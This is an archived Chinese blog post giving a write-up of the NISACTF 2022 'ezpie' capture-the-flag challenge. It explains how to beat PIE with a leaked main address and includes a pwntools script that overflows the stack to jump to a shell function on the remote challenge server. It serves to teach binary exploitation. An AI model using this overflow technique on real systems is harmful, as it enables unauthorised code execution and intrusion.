---
title: PWN入门-ret2pie做题
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/01/26/PWN%E5%85%A5%E9%97%A8-ret2pie%E5%81%9A%E9%A2%98
published_at: '2024-01-26'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- PWN
summary: PWN入门-ret2pie做题[NISACTF 2022]ezpiePIE保护时基地址随机，先泄漏main地址，直接给了。计算偏移算shell函数地址。 123456789101112from pwn import *context(log_level='debug',os='linux',arch='i386')p=...
license: 版权归原作者所有
content_hash: sha256:ef2b7d4f70e142608049efd1e3e8cbd58a4db9871c23adac8679039381a81c5d
---

> **原文标题**：PWN入门-ret2pie做题
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/01/26/PWN%E5%85%A5%E9%97%A8-ret2pie%E5%81%9A%E9%A2%98>
> **发布日期**：2024-01-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## [NISACTF 2022]ezpie

PIE保护时基地址随机，先泄漏main地址，直接给了。计算偏移算shell函数地址。

```python
from pwn import *
context(log_level='debug',os='linux',arch='i386')
p=remote("node5.anna.nssctf.cn",28166)
p.recvuntil("0x") #地址前缀0x
main_addr=int(p.recv(8),16) #8位地址以16进制形式读
p.recvuntil("Input:")
elf_base=main_addr-0x770 #计算偏移
stack_overflow=b'a'*(0x28+4)
shell_addr=p32(elf_base+0x80f) #求真实shell地址
payload1=flat([stack_overflow,shell_addr])
p.sendline(payload1)
p.interactive()
```
